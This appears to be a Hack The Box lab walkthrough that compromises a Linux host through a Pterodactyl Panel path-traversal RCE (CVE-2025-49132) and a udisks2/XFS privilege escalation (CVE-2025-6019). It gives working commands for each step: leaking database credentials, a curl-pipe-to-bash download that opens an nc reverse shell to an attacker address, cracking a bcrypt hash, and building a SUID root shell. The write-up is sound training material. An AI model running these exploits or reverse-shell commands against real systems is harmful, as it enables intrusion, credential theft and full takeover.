#lab  #HTB #Level-Medium #Linux #CVE-2025-49132  #CVE-2025-6019 #udisks2LPE #XFSFilesystemAbuse  #T1190 #T1059 #T1552 #T1552 #T1078 #T1070


### **MITRE ATT&CK Techniques Mapping**

| **Tactic**           | **Technique ID** | **Technique**                                 | **Details / Evidence**                          |
| -------------------- | ---------------- | --------------------------------------------- | ----------------------------------------------- |
| Initial Access       | T1190            | Exploit Public-Facing Application             | CVE-2025-49132 — RCE in Pterodactyl Panel       |
| Execution            | T1059.007        | Command and Scripting Interpreter: JavaScript | RCE via `locale.json` interpretation            |
| Credential Access    | T1552.001        | Unsecured Credentials: Credentials in Files   | Database credentials in `config` / `.env` files |
| Credential Access    | T1003.008        | OS Credential Dumping: Application Tokens     | Panel user password hashes                      |
| Lateral Movement     | T1078.002        | Valid Accounts: Domain Accounts               | SSH access using valid credentials              |
| Privilege Escalation | T1068            | Exploitation for Privilege Escalation         | CVE-2025-6019 — udisks2 / libblockdev race      |
| Defense Evasion      | T1070.004        | Indicator Removal: File Deletion              | Removal of temporary shell artifacts            |

### **Main CVEs exploited:**

- **CVE-2025-49132** – Pterodactyl Panel unauthenticated RCE via locale.json path traversal
- **CVE-2025-6019** – udisks2/libblockdev LPE via XFS resize race condition

## Initial Enumeration

### Port Scan

```bash
$ nmap -Pn -n --min-rate 5000 --open -sCV -p- -oN nmap-full 10.129.4.0
```

**Open ports:**

```
22/tcp  open  ssh     OpenSSH 9.6p1 Ubuntu (protocol 2.0)
80/tcp  open  http    nginx 1.21.5
    |_http-title: Did not follow redirect to http://pterodactyl.htb/
```

### Virtual Host Discovery

The web server redirects to http://pterodactyl.htb/.

Added to /etc/hosts:

```
10.129.4.0    pterodactyl.htb
```


**Subdomain Fuzzing**

```bash
$ ffuf -u http://pterodactyl.htb -H "Host:FUZZ.pterodactyl.htb" \
     -w subdomains-top1million-5000.txt -mc 200,302 -fs 0 -c
```


**Interesting findings:**

```
panel           [Status: 200, ...]
play            [Status: 302, ...]
```

## Phase 1 – Initial Access (Unauthenticated RCE)

### Pterodactyl Panel v1.11.10 – CVE-2025-49132

**Vulnerability:** Path traversal + arbitrary code execution via /locales/locale.json (no authentication required)

**Example request to leak database config:**

```bash
$ curl "http://panel.pterodactyl.htb/locales/locale.json?locale=../../../pterodactyl&namespace=config/database" | jq
```

**Leaked credentials:**

```json
"mysql": {
  "host": "127.0.0.1",
  "database": "panel",
  "username": "pterodactyl",
  "password": "PteraPanel"
}
```


### Getting a reverse shell as wwwrun

Using a CVE-2025-49132 exploit PoC:

```bash
$ python3 exploit-2025-49132.py \
  --url http://panel.pterodactyl.htb \
  --cmd "curl http://10.10.16.xxx/shell.sh | bash"
```

**shell.sh (simple reverse shell):**

```bash
#!/bin/bash
rm -f /tmp/f; mkfifo /tmp/f
cat /tmp/f | /bin/sh -i 2>&1 | nc 10.10.16.xxx 4444 >/tmp/f
```

**On attacker machine:**

```bash
$ python3 -m http.server 80
$ nc -lvnp 4444
```
→ Reverse shell as user wwwrun

# Extracting panel user credentials

Using the DB credentials and find the bcrypt hash of user phileasfogg3:

```
 $2y$10$PwO0TBZA8hLB6nuSsxRqoOuXuGi3I4AVVN2IgE7mZJLzky1vGC9Pi
```

**Crack**

```bash
$ $ john --format=bcrypt --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
!QAZ2wsx
```

**Password recovered:** !QAZ2wsx

**Valid credentials:**

```
Username: phileasfogg3
Password: !QAZ2wsx
```


# SSH Access

```bash
ssh phileasfogg3@10.129.4.0
```

**User flag:** /home/phileasfogg3/user.txt

## Phase 2 – Privilege Escalation to root (CVE-2025-6019)

**Hint found in /var/mail/phileasfogg3:**

> Unusual activity has been observed from the udisks daemon (udisksd)...

**Vulnerability:** CVE-2025-6019 – Race condition in udisks2/libblockdev when resizing XFS loop-mounted images → temporary SUID root binary

### Preparation on attacker machine

```bash
dd if=/dev/zero of=xfs.image bs=1M count=300
sudo mkfs.xfs -f xfs.image
mkdir xfsmnt
sudo mount xfs.image xfsmnt
sudo cp /bin/bash xfsmnt/bash
sudo chmod 4755 xfsmnt/bash
sudo umount xfsmnt
```

**Transfer:**

```bash
scp xfs.image phileasfogg3@10.129.4.0:/tmp/xfs_real.image
```

### Exploitation on target (as phileasfogg3)

```bash
# Stop interfering watcher if present
killall -KILL gvfs-udisks2-volume-monitor 2>/dev/null

# Create loop device
udisksctl loop-setup --file /tmp/xfs_real.image --no-user-interaction
# → /dev/loop0 (or similar)

# Background watcher for the temporary SUID binary
while true; do
  ls -l /tmp/blockdev*/bash 2>/dev/null && break
  sleep 3
done &

# Trigger the race via resize (will error, but that's expected)
gdbus call --system \
  --dest org.freedesktop.UDisks2 \
  --object-path /org/freedesktop/UDisks2/block_devices/loop0 \
  --method org.freedesktop.UDisks2.Filesystem.Resize 0 '{}'
```

**Result (race succeeds):**

```
-rwsr-xr-x 1 root root ... /tmp/blockdev.XXXXXX/bash
```

**Root shell:**

```bash
/tmp/blockdev.XXXXXX/bash -p
whoami
# root
```

**Root flag:** /root/root.txt
